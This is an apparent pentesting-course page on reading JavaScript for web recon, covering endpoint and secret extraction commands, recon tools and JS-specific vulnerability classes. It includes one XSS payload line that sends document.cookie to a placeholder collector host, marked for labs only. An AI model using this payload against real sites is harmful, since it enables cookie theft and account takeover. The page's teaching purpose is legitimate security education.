![banner](https://capsule-render.vercel.app/api?type=rect&color=0:F7DF1E,100:C9B400&height=100&section=header&text=JavaScript%20for%20Hackers&fontSize=30&fontColor=000000)

[← Back to Academy home](../README.md)

JavaScript runs the client side of every modern web app — which makes it both an attack surface *and* a goldmine of information the developers didn't mean to expose. If you do web pentesting, you must read JS.

## 🧠 Why JS Is A Hacker's Best Friend

Modern apps ship enormous JavaScript bundles to the browser. That code frequently contains: API endpoints the UI doesn't obviously use, hardcoded keys and secrets, hidden admin functionality, and the exact client-side logic you need to understand to find DOM XSS. The front end *hands you* a map of the back end — if you know how to read it.

## 🔍 Mining JavaScript For Recon

```bash
# pull every JS file a page loads, then extract endpoints and secrets from them
katana -u https://target.com -jc | grep "\.js$" | tee jsfiles.txt

# extract endpoints hidden in bundles
cat jsfiles.txt | while read url; do
  curl -s "$url" | grep -oE '"(/[a-zA-Z0-9_/-]+)"'
done | sort -u
```

| Tool | What it finds in JS |
| --- | --- |
| [LinkFinder](https://github.com/GerbenJavado/LinkFinder) | Endpoints hidden inside JS files |
| [SecretFinder](https://github.com/m4ll0k/SecretFinder) | API keys, tokens, secrets left in client code |
| Browser DevTools | Set breakpoints, read the real client-side logic live |
| [JS Beautifier](https://beautifier.io/) | Un-minify obfuscated bundles into readable code |

## 🧬 JavaScript As An Attack Surface

- **DOM-based XSS** — the vulnerable sink is in the JS itself (`innerHTML`, `eval`, `document.write` consuming `location.hash` or `postMessage`). You *cannot* find this class without reading JS — it never appears in raw HTTP traffic. See the [Web track](web-pentesting.md).
- **Prototype pollution** — a JS-specific class where polluting `Object.prototype` corrupts the whole app's behavior
- **Insecure `postMessage` handlers** — cross-origin message handlers that trust any sender
- **Client-side auth logic** — anything the client decides (feature flags, "isAdmin" checks) can be tampered with

## 🛠️ Writing JS For Offense

```javascript
// the shape of an XSS payload that exfiltrates a cookie (lab/authorized demos only)
fetch('https://your-collector/x?c=' + encodeURIComponent(document.cookie));
```

You'll also write JS for: browser-extension analysis, Burp/ZAP scripting, and understanding Node.js server-side vulnerabilities (command injection via `child_process`, SSRF, insecure deserialization).

## 📚 Free Learning

| Resource | Why it matters |
| --- | --- |
| [PortSwigger — DOM-based vulnerabilities](https://portswigger.net/web-security/dom-based) | Free labs for the JS-specific web classes |
| [MDN JavaScript Guide](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide) | Free, authoritative — understand the language before you break it |
| [freeCodeCamp JavaScript](https://www.freecodecamp.org/learn/javascript-algorithms-and-data-structures/) | Free, full fundamentals |
| [HackTricks — Prototype Pollution / postMessage](https://book.hacktricks.xyz/pentesting-web/deserialization/nodejs-proto-prototype-pollution) | Free deep dives on the JS-specific classes |

## 💡 Tip

On every web engagement, the *first* thing to do after mapping the app is read its JavaScript. More bug bounty wins start with "I found an endpoint/secret in a JS file" than almost any other single technique.

---
[← Back to Academy home](../README.md)
